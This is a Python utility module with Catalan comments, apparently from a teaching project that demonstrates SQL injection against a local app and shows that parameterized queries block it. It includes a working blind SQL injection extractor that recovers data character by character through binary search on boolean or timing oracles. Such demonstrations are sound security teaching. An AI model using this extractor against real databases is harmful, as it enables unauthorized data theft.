# m3: coses comunes dels atacs. els atacs criden les funcions d'operacions.py directament,
# igual que ho faria el menu amb el que escriu l'usuari, pero saltant-se la validacio del menu:
# aixi es veu que el que atura l'atac a main son les consultes parametritzades, no nomes el filtre

import logging
import sys
import time

sys.path.insert(0, "/projecte/app")
logging.disable(logging.CRITICAL)  # els errors de mysql no s'han de barrejar amb la sortida de l'atac

import operacions  # noqa: E402
from connexio import ErrorApp  # noqa: E402


def titol(text):
    print("\n" + "=" * 70 + f"\n{text}\n" + "=" * 70)


def cronometrar(funcio, *args):
    inici = time.perf_counter()
    try:
        funcio(*args)
    except ErrorApp:
        pass
    return time.perf_counter() - inici


def extreure(oracle, expressio, maxim=80):
    """Cerca binaria caracter a caracter: oracle(condicio) diu si la condicio sql es certa."""
    text = ""
    for pos in range(1, maxim + 1):
        if not oracle(f"ASCII(SUBSTRING(({expressio}),{pos},1)) > 0"):
            break
        baix, alt = 32, 126
        while baix < alt:
            mig = (baix + alt) // 2
            if oracle(f"ASCII(SUBSTRING(({expressio}),{pos},1)) > {mig}"):
                baix = mig + 1
            else:
                alt = mig
        text += chr(baix)
        print(f"\r  {text}", end="", flush=True)
    print()
    return text
